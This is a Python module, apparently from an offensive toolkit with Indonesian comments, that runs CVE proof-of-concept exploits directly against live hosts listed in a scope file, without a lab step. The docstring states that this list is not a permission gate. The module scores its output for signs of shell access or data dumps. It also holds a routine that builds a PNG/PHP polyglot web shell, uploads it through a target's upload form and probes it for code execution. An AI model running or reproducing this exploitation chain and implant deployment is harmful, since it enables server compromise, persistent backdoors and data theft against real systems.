"""auto_chain: jalankan PoC CVE yang SUDAH tervalidasi di lab, langsung ke target.

Lab tidak dipakai lagi di sini: validasi lab sudah selesai di percobaan awal.
Chain = cek target -> jalankan driver ke host -> simpan bukti.

    python menvora_tools.py auto_chain                 # daftar chain
    python menvora_tools.py auto_chain CVE-2026-1234    # ke semua host di scope.json
    python menvora_tools.py auto_chain CVE-2026-1234 --target https://host

Host yang boleh = isi `scope.json` (daftar aset operator), bukan gate izin.
"""
from __future__ import annotations

import argparse
import json
import re
import secrets
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

CVES = Path("/var/lib/openbot/OpenBot/Shared/imphnen/pentest/work/cves")
PUBLIC = Path("/var/lib/openbot/OpenBot/Shared/imphnen/pentest/work/cves-public")
SCOPE = Path("/var/lib/openbot/OpenBot/Shared/imphnen/pentest/scope.json")
REPORTS = Path(__file__).parent.parent / "reports"
IMPLANT = Path("/data/workspace/Decepticon/menvora-recovery/payloads/php-implant")
CHAINS = Path(__file__).parent.parent / "chains"
LEDGER = REPORTS / "ledger.json"

# penanda di output driver -> level bukti (hanya eksplisit, tanpa tebakan)
LEVEL_MARKERS = [
    (4, (r"uid=\d+\(", r"uid=\d+\b", r"\broot:x:0:0", r"FLAG-[A-Z0-9]", r"shell acquired")),
    (3, (r"ROWS=\d+", r"rows?=\d+", r"secret", r"dump", r"ADMIN-FLAG")),
    (2, (r"/etc/passwd", r"stack trace", r"SQLSTATE", r"version", r"disclosure")),
]


def level_of(folder: Path) -> int:
    verdict = folder / "verdict.md"
    if not verdict.exists():
        return 0
    for line in verdict.read_text(errors="replace").splitlines():
        m = re.search(r"Level:\s*\**\s*L(\d)", line)
        if m:
            return int(m.group(1))
    return 0


def poc_files(folder: Path) -> list[Path]:
    d = folder / "poc"
    if not d.exists():
        return []
    return sorted(d.glob("*.py")) + sorted(d.glob("*.sh"))


def targetable(poc: Path) -> bool:
    """Driver dianggap targetable kalau membaca argumen/URL dari command line."""
    text = poc.read_text(errors="replace")
    return "sys.argv" in text or "$1" in text


def discover(include_public: bool = True) -> list[Path]:
    out = []
    for root in ([CVES] + ([PUBLIC] if include_public else [])):
        if not root.exists():
            continue
        for folder in sorted(root.iterdir()):
            if folder.is_dir() and level_of(folder) >= 2 and any(targetable(p) for p in poc_files(folder)):
                out.append(folder)
    return out


def scope_targets() -> list[str]:
    if not SCOPE.exists():
        return []
    try:
        return [t for t in json.loads(SCOPE.read_text()).get("targets", [])]
    except (json.JSONDecodeError, OSError):
        return []


def in_scope(url: str) -> bool:
    host = (url.split("//")[-1].split("/")[0].split(":")[0] or "").lower()
    return any(host == t.lower() or host.endswith("." + t.lower()) for t in scope_targets())


def banner(url: str) -> dict:
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=15) as r:
            return {"status": r.status, "server": r.headers.get("Server", ""),
                    "php": r.headers.get("X-Powered-By", "")}
    except Exception as exc:  # noqa: BLE001
        return {"error": type(exc).__name__}


def target_versions(base: str) -> dict:
    """Ambil versi runtime/framework target (reuse recon_deep)."""
    try:
        import recon_deep
    except ImportError:
        return {}
    home = recon_deep.fetch(base)
    return recon_deep.version_hunt(base, recon_deep.tech(home))


def preflight(item: dict, versions: dict) -> dict:
    """Apakah target masuk rentang versi CVE? Parsed dari deskripsi NVD.

    Deskripsi PHP memuat beberapa cabang, mis. "8.2.* before 8.2.31, 8.3.*
    before 8.3.31, 8.4.* before 8.4.21". Cabang yang cocok dengan versi target
    yang dipakai, bukan ceiling terbesar.
    """
    desc = (item.get("description") or "")
    product = (item.get("product") or "").lower()
    branches = re.findall(r"(\d+\.\d+)(?:\.\*|\.x)?[^.\n]{0,12}?before (\d+\.\d+(?:\.\d+)?)", desc)
    if not branches:
        return {"applicable": None, "reason": "rentang versi tidak terbaca dari deskripsi"}
    version = ""
    if "php" in product:
        version = versions.get("php_version", "")
    elif "laravel" in product:
        version = versions.get("laravel_version", "")
    if not version:
        return {"applicable": None, "reason": f"versi target untuk {product} tidak terdeteksi",
                "branches": branches}

    def parse(v):
        return tuple(int(x) for x in re.findall(r"\d+", v))

    tup = parse(version)
    mm = f"{tup[0]}.{tup[1]}" if len(tup) >= 2 else ""
    for prefix, ceiling in branches:
        if prefix == mm:
            ceil = parse(ceiling)
            t = tup + (0,) * (len(ceil) - len(tup))
            applies = t < ceil
            return {"applicable": applies, "target_version": version,
                    "branch": f"{prefix}.x", "fixed_at": ceiling,
                    "reason": ("target di bawah fix di cabang ini" if applies
                               else f"target {version} >= fix {ceiling} di cabang {prefix}.x")}
    return {"applicable": None, "reason": f"cabang {mm}.x tidak ada di rentang CVE",
            "branches": branches}


# Bukti negatif: kalau ini muncul, klaim sukses di output diabaikan.
FAILURE_MARKERS = [
    r"Traceback \(most recent call last\)",
    r"\bnot vulnerable\b",
    r"\bROWS=0\b",
    r"\bno match\b",
    r"\bFAIL\b",
    r"\bBLOCKED\b",
    r"\bblocked by (?:waf|cloudflare)\b",
    r"\btimeout\b",
    r"Connection refused",
    r"Name or service not known",
]

# Level 3/4 hanya sah kalau ada DATA konkret, bukan kata "secret" saja.
CONCRETE = {
    4: (r"uid=\d+\(", r"\bgid=\d+\(", r"FLAG-[A-Z0-9]{3,}", r"root:x:0:0", r"shell acquired"),
    3: (r"ROWS=[1-9]\d*\s*\[.*\S.*\]", r"ADMIN-FLAG", r"[A-Za-z0-9_]*TOKEN-[A-Z0-9]{3,}",
        r"[A-Za-z0-9_]*APIKEY-[A-Z0-9]{3,}"),
}


def assess(output: str, proof_dir: Path | None = None, started_at: float = 0.0) -> dict:
    """Tentukan level bukti + keyakinan, dengan penjaga false positive.

    Aturan:
      - penanda kegagalan membatalkan klaim sukses (respon 200 bukan bukti);
      - L4 butuh uid/gid/FLAG; L3 butuh baris data konkret;
      - artefak proof yang dibuat setelah run menaikkan keyakinan ke high.
    """
    fails = [p for p in FAILURE_MARKERS if re.search(p, output)]
    level = 0
    for lv, pats in LEVEL_MARKERS:
        if any(re.search(p, output) for p in pats):
            level = max(level, lv)
    concrete = level >= 3 and any(re.search(p, output) for p in CONCRETE.get(level, ()))
    if fails and not concrete:
        return {"level": 0, "confidence": "low", "reasons": [f"failure marker: {f}" for f in fails[:3]]}
    if level >= 3 and not concrete:
        return {"level": 2, "confidence": "low",
                "reasons": ["klaim L3+ tanpa data konkret", *[f"failure marker: {f}" for f in fails[:2]]]}
    artifact = False
    if proof_dir and proof_dir.exists():
        artifact = any(f.stat().st_mtime >= started_at for f in proof_dir.rglob("*") if f.is_file())
    confidence = "high" if (concrete and not fails) or (level >= 3 and artifact) else ("medium" if level else "low")
    reasons = []
    if fails:
        reasons += [f"failure marker (diabaikan karena ada data konkret): {f}" for f in fails[:2]]
    if artifact:
        reasons.append("artefak proof baru dibuat saat run")
    return {"level": level, "confidence": confidence, "reasons": reasons}


def ledger_key(cve: str, target: str) -> str:
    return f"{cve}|{target}"


def load_ledger() -> dict:
    return json.loads(LEDGER.read_text()) if LEDGER.exists() else {}


def save_ledger(data: dict) -> None:
    LEDGER.parent.mkdir(parents=True, exist_ok=True)
    LEDGER.write_text(json.dumps(data, indent=1, sort_keys=True))


def already_done(cve: str, target: str) -> int:
    entry = load_ledger().get(ledger_key(cve, target), {})
    if time.time() - entry.get("ts", 0) < 86400 and entry.get("level", 0) >= 2:
        return entry["level"]
    return 0


def record(cve: str, target: str, level: int) -> None:
    data = load_ledger()
    data[ledger_key(cve, target)] = {"ts": int(time.time()), "level": level}
    save_ledger(data)


def snapshot(url: str) -> dict:
    """Kontrol negatif: keadaan host sebelum payload dikirim."""
    import hashlib
    r = fetch_basic(url)
    body = r.get("body", "")
    return {"status": r.get("status"), "len": len(body),
            "sha256": hashlib.sha256(body.encode("utf-8", "replace")).hexdigest()[:16],
            "ts": time.time()}


def oracle_check(url: str, before: dict) -> dict:
    """Bandingkan keadaan host sesudah run dengan baseline."""
    after = snapshot(url)
    changed = (after["sha256"] != before["sha256"]) or (after["status"] != before["status"])
    return {"changed": changed, "before": before, "after": after}


def fetch_basic(url: str, timeout: int = 15) -> dict:
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0", "Accept": "*/*"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return {"status": r.status, "body": r.read(200000).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": (e.read(100000).decode("utf-8", "replace") if e.fp else "")}
    except Exception:  # noqa: BLE001
        return {"status": 0, "body": ""}


def run_live(cve: str, base: str) -> dict:
    folders = [f for f in discover() if f.name == cve] or [d for d in _all_folders() if d.name == cve]
    if not folders:
        return {"cve": cve, "target": base, "error": "tidak ada driver PoC"}
    folder = folders[0]
    if not in_scope(base):
        return {"cve": cve, "target": base, "error": "host tidak ada di scope.json"}
    head = banner(base)
    item = {}
    try:
        import web_cve
        item = web_cve.lookup(cve)
    except ImportError:
        pass
    versions = target_versions(base) if item else {}
    pre = preflight(item, versions) if item else {"applicable": None, "reason": "CVE tidak ada di indeks"}
    if pre.get("applicable") is False:
        report = {"cve": cve, "mode": "live", "target": base, "banner": head,
                  "preflight": pre, "applicable": False, "ok": False,
                  "skipped": "target sudah di atas versi fix",
                  "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
        REPORTS.mkdir(parents=True, exist_ok=True)
        (REPORTS / f"auto-chain-{cve}-{int(time.time())}.json").write_text(json.dumps(report, indent=1))
        return report
    pocs = [p for p in poc_files(folder) if targetable(p)]
    if not pocs:
        return {"cve": cve, "target": base, "preflight": pre, "applicable": False,
                "reason": "driver hanya lab-orchestrator, tidak menerima target"}
    done = already_done(cve, base)
    if done:
        return {"cve": cve, "target": base, "preflight": pre, "skipped": f"sudah L{done} < 24 jam"}
    baseline = snapshot(base)
    started_at = time.time()
    steps = []
    for poc in pocs:
        cmd = f"python3 {poc} {base}" if poc.suffix == ".py" else f"bash {poc} {base}"
        t0 = time.time()
        try:
            proc = subprocess.run(cmd, shell=True, cwd=str(folder), capture_output=True, text=True, timeout=900)
            steps.append({"step": f"live-{poc.stem}", "run": cmd, "exit": proc.returncode,
                          "out": (proc.stdout or "")[-1500:], "err": (proc.stderr or "")[-500:],
                          "s": round(time.time() - t0, 1)})
        except subprocess.TimeoutExpired:
            steps.append({"step": f"live-{poc.stem}", "run": cmd, "exit": -1, "err": "timeout"})
    combined = "\n".join((st.get("out") or "") + (st.get("err") or "") for st in steps)
    verdict = assess(combined, folder / "proof", started_at)
    level = verdict["level"]
    oracle = oracle_check(base, baseline)
    if oracle.get("changed") is False and level >= 2 and verdict["confidence"] != "high":
        verdict["reasons"].append("tidak ada perubahan state pada target (oracle)")
        verdict["confidence"] = "low"
    record(cve, base, level if verdict["confidence"] != "low" else 0)
    report = {"cve": cve, "mode": "live", "target": base, "banner": head, "preflight": pre,
              "proof_level": level, "verdict": verdict, "oracle": oracle, "steps": steps,
              "ok": level >= 2 and verdict["confidence"] != "low",
              "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    REPORTS.mkdir(parents=True, exist_ok=True)
    (REPORTS / f"auto-chain-{cve}-{int(time.time())}.json").write_text(json.dumps(report, indent=1))
    return report


def _implant_build() -> dict:
    """Build ulang implant (kunci baru) dan kembalikan path + kunci."""
    subprocess.run([sys.executable, str(IMPLANT / "build.py")], cwd=IMPLANT,
                   capture_output=True, text=True, timeout=300)
    key = (IMPLANT / "decept.key").read_text().strip()
    return {"png": IMPLANT / "decept.png", "php": IMPLANT / "decept.php", "key": key}


def _multipart(url: str, field: str, filename: str, data: bytes, ctype: str) -> dict:
    boundary = "----d" + secrets.token_hex(12)
    body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; "
            f"filename=\"{filename}\"\r\nContent-Type: {ctype}\r\n\r\n").encode() + data
    body += f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "Mozilla/5.0"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return {"status": r.status, "body": r.read().decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode("utf-8", "replace")}
    except Exception as exc:  # noqa: BLE001
        return {"status": 0, "error": f"{type(exc).__name__}: {exc}"}


def deploy_implant(base: str, upload_url: str, field: str = "f",
                   filename: str = "decept.png") -> dict:
    """Upload polyglot implant lalu verifikasi probe bertanda tangan.

    Ini langkah pasca-upload: kalau file berhasil ditulis ke direktori yang
    dieksekusi, probe membuktikan kode kita berjalan (L4), bukan sekadar 200 OK.
    """
    files = _implant_build()
    up = _multipart(upload_url, field, filename, files["png"].read_bytes(), "image/png")
    stored = ""
    try:
        stored = json.loads(up.get("body") or "{}").get("stored", "")
    except (json.JSONDecodeError, TypeError):
        pass
    steps = [{"step": "upload", "status": up.get("status"), "error": up.get("error"),
              "stored": stored, "body": (up.get("body") or "")[:300]}]
    level = 0
    if stored:
        rel = "/" + stored.split("/webroot/", 1)[-1].lstrip("/") if "/webroot/" in stored else stored
        url = base.rstrip("/") + rel
        sys.path.insert(0, str(IMPLANT))
        from client import send  # type: ignore
        try:
            out = send(url, bytes.fromhex(files["key"]), "p").decode("utf-8", "replace")
        except Exception as exc:  # noqa: BLE001
            out = f"{type(exc).__name__}: {exc}"
        try:
            probe = json.loads(out)
            level = 4 if {"uid", "php"} <= set(probe) else 2
        except json.JSONDecodeError:
            probe = {}
        steps.append({"step": "probe", "url": url, "level": level,
                      "out": out[:500]})
    report = {"mode": "implant", "target": base, "upload": upload_url, "steps": steps,
              "proof_level": level, "ok": bool(stored) and level >= 2,
              "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    REPORTS.mkdir(parents=True, exist_ok=True)
    (REPORTS / f"implant-chain-{int(time.time())}.json").write_text(
        json.dumps({**report, "key_len": len(files["key"])}, indent=1))
    return report


def _all_folders() -> list[Path]:
    out = []
    for root in (CVES, PUBLIC):
        if root.exists():
            out += [d for d in root.iterdir() if d.is_dir()]
    return out


def write_specs() -> list[Path]:
    """Satu file per CVE: ringkasan driver + host scope. Tanpa langkah lab."""
    CHAINS.mkdir(parents=True, exist_ok=True)
    written = []
    for folder in _all_folders():
        if level_of(folder) < 2 or not poc_files(folder):
            continue
        spec = {"cve": folder.name, "level": level_of(folder),
                "drivers": [p.name for p in poc_files(folder)],
                "targetable": [p.name for p in poc_files(folder) if targetable(p)],
                "targets": scope_targets(),
                "mode": "live"}
        path = CHAINS / f"{folder.name}.json"
        path.write_text(json.dumps(spec, indent=1))
        written.append(path)
    return written


def cli(argv: list[str]) -> int:
    sys.argv = ["auto_chain", *argv]
    return main()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("cve", nargs="?")
    ap.add_argument("--target", default="")
    ap.add_argument("--all", action="store_true")
    ap.add_argument("--limit", type=int, default=5)
    ap.add_argument("--specs", action="store_true")
    ap.add_argument("--implant", action="store_true", help="deploy web shell via --upload")
    ap.add_argument("--upload", default="", help="endpoint upload untuk --implant")
    ap.add_argument("--field", default="f", help="nama field file di form upload")
    args = ap.parse_args()

    if args.implant:
        if not args.upload:
            print(json.dumps({"error": "--implant butuh --upload <url>"}))
            return 2
        base = args.target or (f"https://{scope_targets()[0]}" if scope_targets() else "")
        if not base:
            print(json.dumps({"error": "tidak ada target"}))
            return 2
        print(json.dumps(deploy_implant(base, args.upload, args.field), indent=1)[:4000])
        return 0

    if args.specs or (not args.cve and not args.all):
        written = write_specs()
        print(json.dumps({"chains": len(written), "dir": str(CHAINS),
                          "targets": scope_targets()}, indent=1))
        return 0

    if args.cve:
        targets = [args.target] if args.target else [f"https://{t}" for t in scope_targets()]
        out = [run_live(args.cve, t) for t in targets]
        print(json.dumps(out, indent=1)[:6000])
        return 0

    results = []
    for folder in discover()[: args.limit]:
        for t in (["https://" + x for x in scope_targets()] or [""]):
            if t:
                results.append(run_live(folder.name, t))
    print(json.dumps([{"cve": r["cve"], "target": r.get("target"),
                       "ok": r.get("ok"), "note": r.get("reason") or r.get("error")} for r in results], indent=1))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
